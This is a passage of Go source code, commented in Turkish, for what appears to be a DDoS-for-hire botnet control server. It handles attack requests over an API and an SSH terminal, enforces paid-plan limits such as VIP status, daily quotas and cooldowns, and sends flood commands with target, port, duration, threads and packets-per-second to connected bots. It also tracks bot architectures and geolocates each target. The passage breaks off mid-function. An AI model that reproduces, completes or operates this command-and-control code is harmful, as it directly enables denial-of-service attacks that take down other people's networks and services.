		apiError(w, http.StatusBadRequest, fmt.Sprintf("Gecersiz port: %s (0-65535 olmali)", portStr))
		return
	}
	if portInt == 0 {
		portInt = method.DefaultPort
	}

	// Time parse
	timeInt, timeErr := strconv.Atoi(timeStr)
	if timeErr != nil || timeInt <= 0 {
		apiError(w, http.StatusBadRequest, fmt.Sprintf("Gecersiz sure: %s (pozitif sayi olmali)", timeStr))
		return
	}
	if timeInt < method.MinTime {
		apiError(w, http.StatusBadRequest, fmt.Sprintf("Sure cok kisa. Minimum: %ds", method.MinTime))
		return
	}
	if timeInt > method.MaxTime {
		apiError(w, http.StatusBadRequest, fmt.Sprintf("Sure cok uzun. Maksimum: %ds", method.MaxTime))
		return
	}

	// target_format dogrulamasi
	switch strings.ToLower(method.TargetFormat) {
	case "ip":
		if strings.HasPrefix(host, "http://") || strings.HasPrefix(host, "https://") {
			apiError(w, http.StatusBadRequest, "Bu method icin sadece IP adresi girilmelidir (URL degil).")
			return
		}
		if net.ParseIP(host) == nil {
			apiError(w, http.StatusBadRequest, fmt.Sprintf("Gecersiz IP adresi: %s", host))
			return
		}
	case "http":
		if !strings.HasPrefix(host, "http://") {
			apiError(w, http.StatusBadRequest, "Bu method icin hedef http:// ile baslamalidir.")
			return
		}
	case "https":
		if !strings.HasPrefix(host, "https://") {
			apiError(w, http.StatusBadRequest, "Bu method icin hedef https:// ile baslamalidir.")
			return
		}
	}

	// Blacklist kontrolu
	if blacklisted, blMsg := isBlacklisted(host, method.TargetFormat); blacklisted {
		apiError(w, http.StatusForbidden, blMsg)
		return
	}

	// Kullanici limitleri
	userMaxTime, userConcurrent, userCooldown := getUserLimits(username)

	// Cooldown kontrolu
	if ok2, remaining := checkCooldown(username, userCooldown); !ok2 {
		apiError(w, http.StatusTooManyRequests, fmt.Sprintf("Cooldown suresindeysiniz. Kalan: %ds", remaining))
		return
	}

	// max_time kontrolu
	if userMaxTime > 0 && timeInt > userMaxTime {
		apiError(w, http.StatusBadRequest, fmt.Sprintf("Maksimum saldiri suresini astiniz. Limitiniz: %ds", userMaxTime))
		return
	}

	// Gunluk limit kontrolu + atomik artis
	if ok3, used, limit := checkAndIncrementDailyLimit(username); !ok3 {
		apiError(w, http.StatusTooManyRequests, fmt.Sprintf("Gunluk saldiri limitinize ulastiniz. (%d/%d)", used, limit))
		return
	}

	// Saldiri engelleme kontrolu
	if isAttacksDisabled() {
		decrementDailyCounter(username)
		apiError(w, http.StatusServiceUnavailable, "Saldirilар sistem yoneticisi tarafindan gecici olarak devre disi birakilmistir.")
		return
	}

	// Global + concurrent limit kontrolu
	attack := OngoingAttack{
		Username: username,
		Method:   methodName,
		Target:   host,
		Port:     portInt,
		Time:     timeInt,
		StartAt:  time.Now(),
	}
	configMu.RLock()
	currentMaxAttack := runtimeMaxAttack
	configMu.RUnlock()

	attackID, addOk, limitReason, limitCurrent, limitMax := tryAddOngoing(attack, currentMaxAttack, userConcurrent)
	if !addOk {
		decrementDailyCounter(username)
		var limitMsg string
		switch limitReason {
		case "global_limit":
			limitMsg = fmt.Sprintf("Global saldiri limitine ulasildi. (%d/%d)", limitCurrent, limitMax)
		case "concurrent_limit":
			limitMsg = fmt.Sprintf("Es zamanli saldiri limitinize ulastiniz. (%d/%d)", limitCurrent, limitMax)
		default:
			limitMsg = limitReason
		}
		apiError(w, http.StatusTooManyRequests, limitMsg)
		return
	}

	// Botlara komut gonder
	cmd := fmt.Sprintf("ATTACK|%s|%s|%d|%d|%d|%d\n",
		methodName, host, portInt, timeInt, method.ThreadCount, method.PPS)

	var deadBots []string
	bots.Range(func(key, value interface{}) bool {
		bot := value.(*BotInfo)
		bot.Mu.Lock()
		if _, err := bot.Conn.Write([]byte(cmd)); err != nil {
			bot.Conn.Close()
			deadBots = append(deadBots, key.(string))
		}
		bot.Mu.Unlock()
		return true
	})
	for _, key := range deadBots {
		bots.Delete(key)
	}

	// Attack istatistiklerini guncelle
	incrementUserAttack(username)
	writeLog(attackLogFile, fmt.Sprintf("API_ATTACK user=%s method=%s target=%s port=%d time=%d", username, methodName, host, portInt, timeInt))

	// Saldiri bitis timer'i
	go func(id int, duration int) {
		time.Sleep(time.Duration(duration) * time.Second)
		removeOngoing(id)
	}(attackID, timeInt)

	// IP geo bilgisi (async degil, API response icin sync yapiliyor — max 3s timeout)
	country, asn, isp, region, city := ipGeoInfo(host)

	// Kullanici bilgilerini yeniden oku (guncellenmis olabilir)
	usersMu.RLock()
	freshUser, freshOk := userMap[username]
	var (
		respVip          bool
		respStar         bool
		respRole         string
		respConcurrent   int
		respDailyLimit   int
	)
	if freshOk {
		respVip        = freshUser.Vip
		respStar       = freshUser.Star
		respRole       = freshUser.Role
		respConcurrent = freshUser.Concurrent
		respDailyLimit = freshUser.DailyAttackLimit
	}
	usersMu.RUnlock()

	// Global slot bilgisi ve per-user concurrent kullanim
	ongoingMu.RLock()
	currentOngoing := len(ongoingAttacks)
	userOngoing := 0
	for _, oa := range ongoingAttacks {
		if oa.Username == username {
			userOngoing++
		}
	}
	ongoingMu.RUnlock()

	// Gunluk kullanim
	dailyCountersMu.Lock()
	dailyEntry2 := dailyCounters[username]
	today := time.Now().Format("2006-01-02")
	if dailyEntry2.Date != today {
		dailyEntry2 = dailyEntry{Date: today, Count: 0}
	}
	dailyUsed := dailyEntry2.Count
	dailyCountersMu.Unlock()

	dailyRemaining := 0
	if respDailyLimit > 0 {
		dailyRemaining = respDailyLimit - dailyUsed
		if dailyRemaining < 0 {
			dailyRemaining = 0
		}
	}

	permissionStr := respRole
	if r2 := getRoleOf(username); r2 != nil && r2.RoleName != "" {
		permissionStr = r2.RoleName
	}

	configMu.RLock()
	globalSlot := runtimeMaxAttack
	configMu.RUnlock()

	// apiAttackResponse, JSON cikti sirasini belirlemek icin struct kullanilir.
	// map[string]interface{} Go'da alfabetik siralar; struct field sirasi korunur.
	type apiAttackResponse struct {
		Success          bool   `json:"success"`
		AttackLimit      int    `json:"attack_limit"`
		AttackRemaining  int    `json:"attack_remaining"`
		Target           string `json:"target"`
		Port             int    `json:"port"`
		Time             int    `json:"time"`
		Method           string `json:"method"`
		TargetCountry    string `json:"target_country"`
		TargetCity       string `json:"target_city"`
		TargetRegion     string `json:"target_region"`
		TargetASN        string `json:"target_asn"`
		TargetISP        string `json:"target_isp"`
		Star             bool   `json:"star"`
		Vip              bool   `json:"vip"`
		Permission       string `json:"permission"`
		Concurrent       int    `json:"concurrent"`
		ConcurrentUsed   int    `json:"concurrent_used"`
		GlobalSlot       int    `json:"global_slot"`
		GlobalSlotUsed   int    `json:"global_slot_used"`
	}

	resp := apiAttackResponse{
		Success:         true,
		AttackLimit:     respDailyLimit,
		AttackRemaining: dailyRemaining,
		Target:          host,
		Port:            portInt,
		Time:            timeInt,
		Method:          methodName,
		TargetCountry:   country,
		TargetCity:      city,
		TargetRegion:    region,
		TargetASN:       asn,
		TargetISP:       isp,
		Star:            respStar,
		Vip:             respVip,
		Permission:      permissionStr,
		Concurrent:      respConcurrent,
		ConcurrentUsed:  userOngoing,
		GlobalSlot:      globalSlot,
		GlobalSlotUsed:  currentOngoing,
	}

	w.WriteHeader(http.StatusOK)
	_ = json.NewEncoder(w).Encode(resp)
}

func startSSHServer(port int, config *ssh.ServerConfig) {
	addr := fmt.Sprintf(":%d", port)
	listener, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatal("SSH dinleyici baslatilimadi:", err)
	}
	defer listener.Close()

	fmt.Printf("SSH sunucusu %s portunda calisiyor.\n", addr)

	for {
		conn, err := listener.Accept()
		if err != nil {
			// (terminal log susturuldu)
			continue
		}
		go handleSSHConnection(conn, config)
	}

}

func startBotServer(port int) {
	addr := fmt.Sprintf(":%d", port)
	listener, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatal("Bot TCP sunucusu baslatilimadi:", err)
	}
	defer listener.Close()

	fmt.Printf("Bot TCP sunucusu %s portunda dinleniyor\n", addr)

	for {
		conn, err := listener.Accept()
		if err != nil {
			// (terminal log susturuldu)
			continue
		}
		go handleBotConnection(conn)
	}

}

func handleBotConnection(conn net.Conn) {

	defer conn.Close()
	addr := conn.RemoteAddr().String()

	if tcpConn, ok := conn.(*net.TCPConn); ok {
		tcpConn.SetKeepAlive(true)
		tcpConn.SetKeepAlivePeriod(30 * time.Second)
	}

	reader := bufio.NewReader(conn)

	conn.SetReadDeadline(time.Now().Add(10 * time.Second))
	firstLine, err := reader.ReadString('\n')
	if err != nil {
		// (terminal log susturuldu)
		return
	}
	conn.SetReadDeadline(time.Time{})

	// Bot authentication: Password|Arch
	parts := strings.Split(strings.TrimSpace(firstLine), "|")
	if len(parts) < 2 {
		return
	}
	clientPassword := parts[0]
	arch := parts[1]

	configMu.RLock()
	expectedPassword := runtimeBotPassword
	configMu.RUnlock()

	if clientPassword != expectedPassword {
		return
	}

	bot := &BotInfo{
		Conn: conn,
		Arch: arch,
	}

	bots.Store(addr, bot)

	// (terminal log susturuldu)
	writeLog(connLogFile, fmt.Sprintf("BOT CONNECT ip=%s arch=%s total_bots=%d", addr, arch, getBotCount()))

	defer func() {
		bots.Delete(addr)
		// (terminal log susturuldu)
		writeLog(connLogFile, fmt.Sprintf("BOT DISCONNECT ip=%s total_bots=%d", addr, getBotCount()))
	}()

	// Ilk deadline: handshake sonrasi ilk PING veya mesaj icin yeterli sure.
	// Loop icinde her iterasyonda deadline sifirlanmaz; yalnizca PING geldiginde
	// uzatilir. Bu sayede PING_INTERVAL (10s) ile deadline (30s) arasinda
	// yeterli tampon kalir ve zamanlama kaynaklı sahte disconnect olmaz.
	conn.SetReadDeadline(time.Now().Add(30 * time.Second))

	for {

		line, err := reader.ReadString('\n')

		if err != nil {

			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				// (terminal log susturuldu)
			} else if err != io.EOF {
				// (terminal log susturuldu)
			}

			return
		}

		msg := strings.TrimSpace(line)

		if msg == "PING" {
			// PING alındığında deadline'ı yenile; bir sonraki PING'e kadar
			// yeterli tampon birakilir (PING_INTERVAL 10s + tampon = 30s).
			conn.SetReadDeadline(time.Now().Add(30 * time.Second))
			continue
		}

		// (terminal log susturuldu)
	}

}

func handleSSHConnection(conn net.Conn, config *ssh.ServerConfig) {

	defer conn.Close()

	sshConn, chans, reqs, err := ssh.NewServerConn(conn, config)

	if err != nil {
		// (terminal log susturuldu)
		return
	}

	defer sshConn.Close()

	user := sshConn.User()

	// (terminal log susturuldu)
	writeLog(loginLogFile, fmt.Sprintf("SSH CONNECT ip=%s user=%s", sshConn.RemoteAddr(), user))
	defer writeLog(loginLogFile, fmt.Sprintf("SSH DISCONNECT ip=%s user=%s", sshConn.RemoteAddr(), user))

	go ssh.DiscardRequests(reqs)

	for newChannel := range chans {

		if newChannel.ChannelType() != "session" {

			newChannel.Reject(ssh.UnknownChannelType, "bilinmeyen kanal tipi")

			continue
		}

		channel, requests, err := newChannel.Accept()

		if err != nil {

			// (terminal log susturuldu)

			continue
		}

		go handleSSHSession(channel, requests, user)
	}

}

// solveCaptcha terminalde kullaniciya rastgele bir matematik sorusu sorar.
// Yanlis cevap verilirse false, dogru cevap verilirse true doner.
// Soru formatlari: toplama, cikarma, carpma.
// restorePrompt: captcha bittikten sonra terminal prompt'una geri yuklenecek deger.
func solveCaptcha(terminal *term.Terminal, restorePrompt string) bool {
	ops := []string{"+", "-", "*"}
	op := ops[rand.Intn(len(ops))]

	a := rand.Intn(20) + 1
	b := rand.Intn(20) + 1

	var correct int
	switch op {
	case "+":
		correct = a + b
	case "-":
		correct = a - b
	case "*":
		correct = a * b
	}

	// Soruyu dogrudan prompt olarak set ediyoruz; boylece ReadLine cevap
	// alinirken terminal prompt'u soru metni olur. ReadLine donunce — dogru
	// veya yanlis — prompt hemen orijinal degerine restore edilir; bu sayede
	// captcha sonrasinda giris beklenirken bos prompt gorunmez.
	question := fmt.Sprintf("[CAPTCHA] Guvenlik sorusu: %d %s %d = ? ", a, op, b)
	terminal.SetPrompt(question)
	answer, err := terminal.ReadLine()
	terminal.SetPrompt(restorePrompt) // Her durumda geri yukle
	if err != nil {
		return false
	}

	ans, err := strconv.Atoi(strings.TrimSpace(answer))
	if err != nil || ans != correct {
		terminal.Write([]byte("[CAPTCHA] Yanlis cevap! Baglanti kesiliyor...\r\n"))
		return false
	}

	terminal.Write([]byte("[CAPTCHA] Dogru! Hosgeldiniz.\r\n"))
	return true
}

func handleSSHSession(channel ssh.Channel, requests <-chan *ssh.Request, username string) {

	defer channel.Close()

	go func() {

		for req := range requests {

			switch req.Type {

			case "pty-req", "shell":

				req.Reply(true, nil)

			default:

				req.Reply(false, nil)
			}
		}
	}()

	terminal := term.NewTerminal(channel, "")

	replace := func(tmpl string) string {

		ongoingCount := len(getOngoing())
		configMu.RLock()
		currentMaxAttack := runtimeMaxAttack
		configMu.RUnlock()

		x86, x64, arm, other, totalBots := getBotArchCounts()

		// Kullanici bilgilerini oku
		usersMu.RLock()
		u, uExists := userMap[username]
		var (
			uRole            = "premium"
			uVip             = "False"
			uStar            = "False"
			uExpiry          = "N/A"
			uExpiryDays      = "N/A"
			uCreation        = "N/A"
			uConcurrent      = "0"
			uMaxTime         = "0"
			uTotalAtk        = "0"
			uLastAtk         = "Never"
			uTheme           = "default"
			uSpam            = "False"
			uBan             = "False"
			uCooldown        = "0"
			uDailyLimit      = "0"
			uDailyUsed       = "0"
			uDailyRemaining  = "0"
		)
		if uExists {
			if u.Role != "" {
				uRole = u.Role
			}
			if u.Vip {
				uVip = "True"
			}
			if u.Star {
				uStar = "True"
			}
			if u.ExpiryDate != "" {
				uExpiry = u.ExpiryDate
				if t, err := time.ParseInLocation("2006-01-02", u.ExpiryDate, time.Local); err == nil {
					days := int(time.Until(t).Hours() / 24)
					if days < 0 {
						days = 0
					}
					uExpiryDays = fmt.Sprintf("%d", days)
				}
			}
			if u.CreationTime != "" {
				uCreation = u.CreationTime
			}
			uConcurrent = fmt.Sprint(u.Concurrent)
			uMaxTime = fmt.Sprint(u.MaxTime)
			uTotalAtk = fmt.Sprint(u.TotalAttacks)
			if u.LastAttack != "" {
				uLastAtk = u.LastAttack
			}
			if u.Theme != "" {
				uTheme = u.Theme
			}
			if u.SpamBypass {
				uSpam = "True"
			}
			if u.Ban {
				uBan = "True"
			}
			uCooldown = fmt.Sprint(u.Cooldown)
			uDailyLimit = fmt.Sprint(u.DailyAttackLimit)
		}
		usersMu.RUnlock()

		// Gunluk kullanim sayacini kilit disinda hesapla (deadlock onleme)
		if uExists {
			dailyCountersMu.Lock()
			entry := dailyCounters[username]
			today := time.Now().Format("2006-01-02")
			if entry.Date != today {
				entry = dailyEntry{Date: today, Count: 0}
			}
			used := entry.Count
			dailyCountersMu.Unlock()

			uDailyUsed = fmt.Sprint(used)
			// daily_attack_limit 0 ise sinirsiz — remaining de 0 goster
			lim := 0
			fmt.Sscan(uDailyLimit, &lim)
			if lim > 0 {
				rem := lim - used
				if rem < 0 {
					rem = 0
				}
				uDailyRemaining = fmt.Sprint(rem)
			}
		}

		// roles.json'daki role_name alanini kullan (varsa), yoksa ham rol anahtarini kullan.
		// getRoleOf kendi icinde usersMu.RLock alir, deadlock onlemek icin yukardaki kilit
		// kaldirildiktan sonra cagirilir.
		if r := getRoleOf(username); r != nil && r.RoleName != "" {
			uRole = r.RoleName
		}

		currentDate := time.Now().Format("2006-01-02")
		currentTime := time.Now().Format("15:04:05")

		r := strings.NewReplacer(
			// Genel sistem placeholder'lari
			"{bots}", fmt.Sprint(totalBots),
			"[total_bots]", fmt.Sprint(totalBots),
			"{user}", username,
			"[username]", username,
			"{ongoing}", fmt.Sprint(ongoingCount),
			"[ongoing]", fmt.Sprint(ongoingCount),
			"{max_attack}", fmt.Sprint(currentMaxAttack),
			"[max_attack]", fmt.Sprint(currentMaxAttack),
			// Bot arch sayilari
			"{x86_bots}", fmt.Sprint(x86),
			"[x86_bots]", fmt.Sprint(x86),
			"{x64_bots}", fmt.Sprint(x64),
			"[x64_bots]", fmt.Sprint(x64),
			"{arm_bots}", fmt.Sprint(arm),
			"[arm_bots]", fmt.Sprint(arm),
			"{other_bots}", fmt.Sprint(other),
			"[other_bots]", fmt.Sprint(other),
			// Kullanici bilgileri
			"{role}", uRole,
			"[role]", uRole,
			"{vip}", uVip,
			"[vip]", uVip,
			"{star}", uStar,
			"[star]", uStar,
			"{expiry_date}", uExpiry,
			"[expiry_date]", uExpiry,
			"{expiry_days}", uExpiryDays,
			"[expiry_days]", uExpiryDays,
			"{creation_time}", uCreation,
			"[creation_time]", uCreation,
			"{concurrent}", uConcurrent,
			"[concurrent]", uConcurrent,
			"{max_time}", uMaxTime,
			"[max_time]", uMaxTime,
			"{total_attacks}", uTotalAtk,
			"[total_attacks]", uTotalAtk,
			"{last_attack}", uLastAtk,
			"[last_attack]", uLastAtk,
			"{theme}", uTheme,
			"[theme]", uTheme,
			"{spam_bypass}", uSpam,
			"[spam_bypass]", uSpam,
			"{ban}", uBan,
			"[ban]", uBan,
			// Cooldown
			"{cooldown}", uCooldown,
			"[cooldown]", uCooldown,
			// Gunluk saldiri limiti
			"{daily_limit}", uDailyLimit,
			"[daily_limit]", uDailyLimit,
			"{daily_used}", uDailyUsed,
			"[daily_used]", uDailyUsed,
			"{daily_remaining}", uDailyRemaining,
			"[daily_remaining]", uDailyRemaining,
			// Tarih/saat
			"{current_date}", currentDate,
			"[current_date]", currentDate,
			"{current_time}", currentTime,
			"[current_time]", currentTime,
		)

		return r.Replace(tmpl)
	}

	// titleTemplate ve updateInterval artik runtime global'lardan okunur
	getTitleTemplate := func() string {
		configMu.RLock()
		defer configMu.RUnlock()
		return runtimeTitleTemplate
	}
	getUpdateInterval := func() time.Duration {
		configMu.RLock()
		defer configMu.RUnlock()
		interval := runtimeTitleUpdateInterval
		if interval <= 0 {
			interval = 5 // varsayilan: 5 saniye; 0 NewTicker'i panic'e sokar
		}
		return time.Duration(interval) * time.Second
	}

	globalTemplatesMu.RLock()
	currentPrompt := replace(globalPromptTemplate)
	globalTemplatesMu.RUnlock()
	terminal.SetPrompt(currentPrompt)

	title := replace(getTitleTemplate())
	terminal.Write([]byte(fmt.Sprintf("\033]0;%s\007", title)))

	// writeTemplateAnimated, rendered bir template stringini terminal'e yazar.
	// config.json'da template_anim=true ise her satiri template_anim_speed saniye
	// arayla yukaridan asagiya dogru smooth sekilde yazdirir (satir satir animasyon).
	// template_anim=false ise tum icerik aninda yazilir (mevcut davranis korunur).
	// template_anim_speed <= 0 ise 0.05 saniye varsayilan deger kullanilir.
	writeTemplateAnimated := func(rendered string) {
		configMu.RLock()
		animEnabled := runtimeTemplateAnim
		animSpeed := runtimeTemplateAnimSpeed
		configMu.RUnlock()

		if !animEnabled {
			terminal.Write([]byte(rendered))
			return
		}

		if animSpeed <= 0 {
			animSpeed = 0.05
		}
		delay := time.Duration(float64(time.Second) * animSpeed)

		lines := strings.Split(rendered, "\r\n")
		for i, ln := range lines {
			if i < len(lines)-1 {
				terminal.Write([]byte(ln + "\r\n"))
				time.Sleep(delay)
			} else if ln != "" {
				terminal.Write([]byte(ln))
			}
		}
	}

	// Banner gosterme yardimci fonksiyonu — cls/clear komutunda da kullanilir.
	// Her cagrimda global store'dan guncel bannerTemplate okunur; reload aninda
	// diger oturumlar da yeni banner'i gorur.
	showBanner := func() {
		// Ekrani temizle (ANSI clear screen + cursor home)
		terminal.Write([]byte("\033[2J\033[H"))
		globalTemplatesMu.RLock()
		tmpl := globalBannerTemplate
		globalTemplatesMu.RUnlock()
		rendered := replace(tmpl)
		rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
		rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
		writeTemplateAnimated(rendered)
	}

	// Oturum acilir acilmaz ban ve expiry kontrolu yapilir.
	// PasswordCallback'te yapilmaz cunku SSH protokolu oradaki hatalari
	// client'a sadece "permission denied" olarak iletir, gercek sebep gizlenir.
	usersMu.RLock()
	sessionUser, sessionUserExists := userMap[username]
	if sessionUserExists {
		if sessionUser.Ban {
			usersMu.RUnlock()
			// banned.tfx template'ini yukle, render et ve goster.
			// Tum replace placeholder'lari desteklenir ([username], {role} vb.)
			globalTemplatesMu.RLock()
			bannedTmpl := globalBannedTemplate
			globalTemplatesMu.RUnlock()
			rendered := replace(bannedTmpl)
			rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
			rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
			terminal.Write([]byte(rendered))
			writeLog(loginLogFile, fmt.Sprintf("LOGIN DENIED user=%s reason=banned", username))
			// 6 saniye bekle, sonra baglantıyi kapat
			time.Sleep(6 * time.Second)
			return
		}
		if sessionUser.ExpiryDate != "" {
			expiryTime, parseErr := time.ParseInLocation("2006-01-02", sessionUser.ExpiryDate, time.Local)
			// Kullanicinin son gununun tamamini vermek icin bitiş tarihi gunun
			// sonuna (23:59:59.999) kadar uzatilir; UTC 00:00'da erken kesme olmaz.
			if parseErr == nil && time.Now().After(expiryTime.AddDate(0, 0, 1).Add(-time.Millisecond)) {
				usersMu.RUnlock()
				terminal.Write([]byte("Hesabinizin suresi dolmustur. Lutfen yonetici ile iletisime gecin.\r\n"))
				writeLog(loginLogFile, fmt.Sprintf("LOGIN DENIED user=%s reason=expired", username))
				return
			}
		}
	}
	usersMu.RUnlock()

	writeLog(loginLogFile, fmt.Sprintf("LOGIN SUCCESS user=%s", username))

	// Captcha aktifse kullanicidan matematik sorusunu coz
	configMu.RLock()
	captchaEnabled := runtimeCaptcha
	configMu.RUnlock()

	if captchaEnabled {
		if !solveCaptcha(terminal, currentPrompt) {
			return
		}
	}

	// Giris banner'ini goster
	showBanner()

	done := make(chan struct{})

	// Kick icin oturumu kaydet; done kanalini kapatarak oturumu sonlandiriyoruz.
	unregister := registerSession(username, func() {
		select {
		case <-done:
		default:
			close(done)
		}
	})
	defer unregister()

	defer func() {
		select {
		case <-done:
		default:
			close(done)
		}
	}()

	// Ticker goroutine: her tick'te guncel interval ve titleTemplate'i okur
	go func() {
		ticker := time.NewTicker(getUpdateInterval())
		defer ticker.Stop()
		for {
			select {
			case <-done:
				return
			case <-ticker.C:
				newInterval := getUpdateInterval()
				ticker.Reset(newInterval)
				newTitle := replace(getTitleTemplate())
				channel.Write([]byte(fmt.Sprintf("\033]0;%s\007", newTitle)))
			}
		}
	}()

	// Kick geldiyse ReadLine'i unblock etmek icin channel'i kapat
	go func() {
		<-done
		channel.Close()
	}()

	for {

		line, err := terminal.ReadLine()

		if err != nil {

			if err != io.EOF {
				// (terminal log susturuldu)
			}

			break
		}

		// done kapandiysa (kick/ban) dongu cik
		select {
		case <-done:
			return
		default:
		}

		line = strings.TrimSpace(line)

		if line == "" {
			continue
		}

		// Her komut oncesi ban ve expiry kontrolu yapilir.
		// Oturum acikken banlanan veya suresi dolan kullanicilari yakalar.
		usersMu.RLock()
		u, userExists := userMap[username]
		if userExists {
			if u.Ban {
				usersMu.RUnlock()
				terminal.Write([]byte("Hesabiniz yasaklanmistir. Baglanti kapatiliyor.\r\n"))
				writeLog(loginLogFile, fmt.Sprintf("SESSION TERMINATED user=%s reason=banned", username))
				return
			}
			if u.ExpiryDate != "" {
				expiryTime, parseErr := time.ParseInLocation("2006-01-02", u.ExpiryDate, time.Local)
				// Kullanicinin son gununun tamamini vermek icin bitiş tarihi gunun
				// sonuna (23:59:59.999) kadar uzatilir; UTC 00:00'da erken kesme olmaz.
				if parseErr == nil && time.Now().After(expiryTime.AddDate(0, 0, 1).Add(-time.Millisecond)) {
					usersMu.RUnlock()
					terminal.Write([]byte("Hesabinizin suresi dolmustur. Baglanti kapatiliyor.\r\n"))
					writeLog(loginLogFile, fmt.Sprintf("SESSION TERMINATED user=%s reason=expired", username))
					return
				}
			}
		}
		usersMu.RUnlock()

		// Yetki durumu her komut islenmeden once handleAdminCommand ve
		// dogrudan kontroller tarafindan degerlendirilir; burada fazladan
		// kontrol gerekmez.

		if line == "cls" || line == "clear" {

			showBanner()

		} else if line == "help" {

			globalTemplatesMu.RLock()
			tmpl := globalHelpTemplate
			globalTemplatesMu.RUnlock()
			rendered := replace(tmpl)
			rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
			rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
			writeTemplateAnimated(rendered)

		} else if line == "admin" {

			if !hasAdminPanelAccess(username) {
				{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			} else {
				globalTemplatesMu.RLock()
				tmpl := globalAdminTemplate
				globalTemplatesMu.RUnlock()
				rendered := replace(tmpl)
				rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
				rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
				writeTemplateAnimated(rendered)
			}

		} else if line == "list" {

			// list.tfx template'ini bot sayilariyla render et
			globalTemplatesMu.RLock()
			tmpl := globalListTemplate
			globalTemplatesMu.RUnlock()
			rendered := replace(tmpl)
			rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
			rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
			writeTemplateAnimated(rendered)

		} else if line == "methods" {

			// methods.tfx template'ini goster — kullanici kendi methodlarini buraya yazar
			globalTemplatesMu.RLock()
			tmpl := globalMethodsTemplate
			globalTemplatesMu.RUnlock()
			rendered := replace(tmpl)
			rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
			rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
			writeTemplateAnimated(rendered)

		} else if line == "plan" {

			globalTemplatesMu.RLock()
			tmpl := globalPlanTemplate
			globalTemplatesMu.RUnlock()
			rendered := replace(tmpl)
			// Normalize newlines for SSH terminal (\n -> \r\n)
			rendered = strings.ReplaceAll(rendered, "\r\n", "\n")
			rendered = strings.ReplaceAll(rendered, "\n", "\r\n")
			writeTemplateAnimated(rendered + "\r\n")

		} else if line == "ongoing" {

			attacks := getOngoing()

			if len(attacks) == 0 {
				terminal.Write([]byte("Aktif saldiri yok.\r\n"))
			} else {
				// Sutun genislikleri dinamik olarak hesaplanir
				colID := 1
				colUser := 5
				colMethod := 8
				colTarget := 5
				colPort := 5
				colTime := 5
				colRem := 4

				for i, a := range attacks {
					idStr := fmt.Sprintf("#%d", i+1)
					if len(idStr) > colID { colID = len(idStr) }
					if len(a.Username) > colUser { colUser = len(a.Username) }
					if len(a.Method) > colMethod { colMethod = len(a.Method) }
					if len(a.Target) > colTarget { colTarget = len(a.Target) }
					portStr := fmt.Sprintf("%d", a.Port)
					if len(portStr) > colPort { colPort = len(portStr) }
					timeStr := fmt.Sprintf("%d", a.Time)
					if len(timeStr) > colTime { colTime = len(timeStr) }
					elapsed := time.Since(a.StartAt)
					remaining := time.Duration(a.Time)*time.Second - elapsed
					if remaining < 0 { remaining = 0 }
					remStr := fmt.Sprintf("%d", int(remaining.Seconds()))
					if len(remStr) > colRem { colRem = len(remStr) }
				}

				// Padding yardimci fonksiyonu
				pad := func(s string, w int) string {
					if len(s) >= w { return s }
					return s + strings.Repeat(" ", w-len(s))
				}

				// Kutu cizgi karakterleri (UTF-8)
				hl := "─"
				vl := "│"
				tl := "┌"; tr := "┐"
				bl := "└"; br := "┘"
				lj := "├"; rj := "┤"
				tj := "┬"; bj := "┴"
				cj := "┼"

				// Sutun icin tekrar eden cizgi blogu
				hbar := func(w int) string { return strings.Repeat(hl, w+2) }

				// Ust border
				topLine := tl +
					hbar(colID) + tj +
					hbar(colUser) + tj +
					hbar(colMethod) + tj +
					hbar(colTarget) + tj +
					hbar(colPort) + tj +
					hbar(colTime) + tj +
					hbar(colRem) + tr + "\r\n"
				terminal.Write([]byte(topLine))

				// Header satiri
				header := vl + " " + pad("ID", colID) + " " + vl +
					" " + pad("USER", colUser) + " " + vl +
					" " + pad("METHOD", colMethod) + " " + vl +
					" " + pad("TARGET", colTarget) + " " + vl +
					" " + pad("PORT", colPort) + " " + vl +
					" " + pad("TIME", colTime) + " " + vl +
					" " + pad("REM", colRem) + " " + vl + "\r\n"
				terminal.Write([]byte(header))

				// Header-data ayirici
				sepLine := lj +
					hbar(colID) + cj +
					hbar(colUser) + cj +
					hbar(colMethod) + cj +
					hbar(colTarget) + cj +
					hbar(colPort) + cj +
					hbar(colTime) + cj +
					hbar(colRem) + rj + "\r\n"
				terminal.Write([]byte(sepLine))

				// Veri satirlari
				for i, a := range attacks {
					elapsed := time.Since(a.StartAt)
					remaining := time.Duration(a.Time)*time.Second - elapsed
					if remaining < 0 { remaining = 0 }
					remSec := int(remaining.Seconds())

					idStr := fmt.Sprintf("#%d", i+1)
					portStr := fmt.Sprintf("%d", a.Port)
					timeStr := fmt.Sprintf("%d", a.Time)
					remStr := fmt.Sprintf("%d", remSec)

					row := vl + " " + pad(idStr, colID) + " " + vl +
						" " + pad(a.Username, colUser) + " " + vl +
						" " + pad(a.Method, colMethod) + " " + vl +
						" " + pad(a.Target, colTarget) + " " + vl +
						" " + pad(portStr, colPort) + " " + vl +
						" " + pad(timeStr, colTime) + " " + vl +
						" " + pad(remStr, colRem) + " " + vl + "\r\n"
					terminal.Write([]byte(row))

					// Satirlar arasi ince ayirici (son satir haric)
					if i < len(attacks)-1 {
						midLine := lj +
							hbar(colID) + cj +
							hbar(colUser) + cj +
							hbar(colMethod) + cj +
							hbar(colTarget) + cj +
							hbar(colPort) + cj +
							hbar(colTime) + cj +
							hbar(colRem) + rj + "\r\n"
						terminal.Write([]byte(midLine))
					}
				}

				// Alt border
				botLine := bl +
					hbar(colID) + bj +
					hbar(colUser) + bj +
					hbar(colMethod) + bj +
					hbar(colTarget) + bj +
					hbar(colPort) + bj +
					hbar(colTime) + bj +
